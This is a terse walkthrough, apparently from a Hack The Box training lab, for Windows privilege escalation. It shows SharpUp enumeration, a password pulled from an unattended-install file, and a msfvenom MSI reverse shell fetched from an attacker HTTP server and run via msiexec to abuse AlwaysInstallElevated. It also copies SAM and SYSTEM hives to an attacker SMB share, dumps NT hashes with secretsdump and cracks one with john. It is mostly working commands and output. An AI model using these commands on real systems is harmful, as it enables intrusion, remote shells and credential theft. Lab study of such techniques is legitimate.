```bash
./sharpup.exe audit
```

give us the path
```
PS C:\users\public> ./sharpup.exe audit

=== SharpUp: Running Privilege Escalation Checks ===
[!] Modifialbe scheduled tasks were not evaluated due to permissions.
[+] Hijackable DLL: C:\Users\htb-student\AppData\Local\Microsoft\OneDrive\21.083.0425.0003\amd64\FileSyncShell64.dll
[+] Associated Process is explorer with PID 6192

=== Always Install Elevated ===
        HKCU: 1
        HKLM: 1


=== Unattended Install Files ===
        C:\Windows\Panther\Unattend.xml



[*] Completed Privesc Checks in 11 seconds
```

we get password
```bash
Inl@n3fr3ight_sup3rAdm1n!
```

answer 2

```bash
 msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.155 LPORT=4444 -f msi -o privesc.msi

```

we also start python server
```bash
python3 -m http.server 7777                                                                 
Serving HTTP on 0.0.0.0 port 7777 (http://0.0.0.0:7777/) ..

```

we also start reverse shell
```bash
nc -nlvp 4444
```

now on victim machine
```bash
 Invoke-WebRequest -Uri http://10.10.14.155:7777/privesc.msi -OutFile C:\Users\Public\privesc.msi
```

lets execute it
```bash
 msiexec /quiet /qn /i C:\Users\Public\privesc.msi
```

we get  a reverse shell
```bash
C:\Users\Administrator\Desktop>type flag.txt
type flag.txt
el3vatEd_1nstall$_v3ry_r1sky
```

answer 3
```bash
mkdir -p /tmp/smbshare
chmod 777 /tmp/smbshare
```

```bash
sudo impacket-smbserver share /tmp/smbshare -smb2support
```

on a victim machine

```bash
copy C:\Users\Public\SAM \\10.10.14.155\share\SAM 
copy C:\Users\Public\SYSTEM \\10.10.14.155\share\SYSTEM

```

let see on our attacker machine
```bash
ls /tmp/smbshare/
SAM  SYSTEM

```

```bash
secretsdump.py -sam SAM -system SYSTEM LOCAL
```

```output
mpacket v0.13.0.dev0+20250528.4535.5b338613 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0xfab4b2e32a415ea36f846b9408aa69af
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:7796ee39fd3a9c3a1844556115ae1a54:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:aad797e20ba0675bbcb3e3df3319042c:::
mrb3n:1001:aad3b435b51404eeaad3b435b51404ee:7796ee39fd3a9c3a1844556115ae1a54:::
htb-student:1002:aad3b435b51404eeaad3b435b51404ee:3c0e5d303ec84884ad5c3b7876a06ea6:::
wksadmin:1003:aad3b435b51404eeaad3b435b51404ee:5835048ce94ad0564e29a924a03510ef:::

```

since wksadmin look unique lets crack it
```bash
john --format=NT hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt

Using default input encoding: UTF-8
Loaded 1 password hash (NT [MD4 256/256 AVX2 8x3])
Warning: no OpenMP support for this hash type, consider --fork=2
Press 'q' or Ctrl-C to abort, almost any other key for status
password1        (wksadmin)     
1g 0:00:00:00 DONE (2025-07-13 19:48) 33.33g/s 6400p/s 6400c/s 6400C/s 123456..november
```







